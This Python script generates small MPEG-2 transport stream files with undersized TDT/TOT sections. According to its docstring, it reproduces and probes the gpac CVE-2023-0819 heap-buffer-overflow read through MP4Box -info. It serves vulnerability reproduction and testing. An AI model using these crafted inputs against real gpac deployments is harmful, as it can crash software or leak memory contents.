#!/usr/bin/env python3
"""Generate minimal MPEG-2 TS files that deliver one TDT or TOT section.

Usage: python3 m2ts_tdt_gen.py OUTDIR

For gpac.cve-2023-0819.  The reported failure is a heap-buffer-overflow read
in gf_m2ts_process_tdt_tot (src/media_tools/mpegts.c): the function reads the
five UTC_time bytes data[0..4] of a TDT/TOT section without checking that the
section data size is at least five.  The section data size delivered to the
function equals the short-section length field (section_start is 3 for a
section with no syntax indicator, and sec->length is 3 + length_field, so
data_size = length_field).

Each file is a stream of 188-byte TS packets on PID 0x0014 (GF_M2TS_PID_TDT_TOT_ST)
with payload_unit_start set; the packet payload is a pointer_field 0x00, then the
PSI section table_id (0x70 TDT or 0x73 TOT), two length bytes encoding the data
size N, then N data bytes, padded with 0xFF.  Varying N probes the data_size < 5
boundary; varying the table_id probes the TDT and TOT branches that both reach
the read.  The files are fed to MP4Box -info, the secb repro command line, so the
probe path (m2tsdmx_probe_data -> gf_m2ts_probe_buffer) is the same path the PoC
takes.
"""
import sys
from pathlib import Path

PID = 0x0014
SYNC = 0x47
NPKT = 16  # several aligned packets so the demux probe recognises the stream as TS


def ts_packet(table_id, data_size, cc):
    # TS header: sync, payload_unit_start + PID high, PID low, scramble/afc/cc
    b1 = 0x40 | ((PID >> 8) & 0x1F)
    b2 = PID & 0xFF
    b3 = 0x10 | (cc & 0x0F)  # adaptation_field_control = 01 (payload only)
    hdr = bytes([SYNC, b1, b2, b3])
    # payload: pointer_field, then section
    # section: table_id, len_hi (syntax_indicator bit 7 = 0), len_lo = data_size
    section = bytes([table_id & 0xFF, (data_size >> 8) & 0x03, data_size & 0xFF])
    section += bytes(data_size)  # N zero data bytes
    payload = bytes([0x00]) + section
    pkt = hdr + payload
    if len(pkt) > 188:
        raise ValueError("payload too large for one packet")
    pkt = pkt + bytes([0xFF]) * (188 - len(pkt))
    return pkt


def write_file(path, table_id, data_size):
    pkts = b"".join(ts_packet(table_id, data_size, i) for i in range(NPKT))
    Path(path).write_bytes(pkts)


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    cases = []
    for name, tid in (("tdt", 0x70), ("tot", 0x73)):
        for n in range(0, 7):
            fn = outdir / f"{name}_size{n}.ts"
            write_file(fn, tid, n)
            cases.append((fn.name, name, tid, n))
    for fn, name, tid, n in cases:
        print(f"{fn}\ttable_id=0x{tid:02x}\tdata_size={n}")


if __name__ == "__main__":
    main()
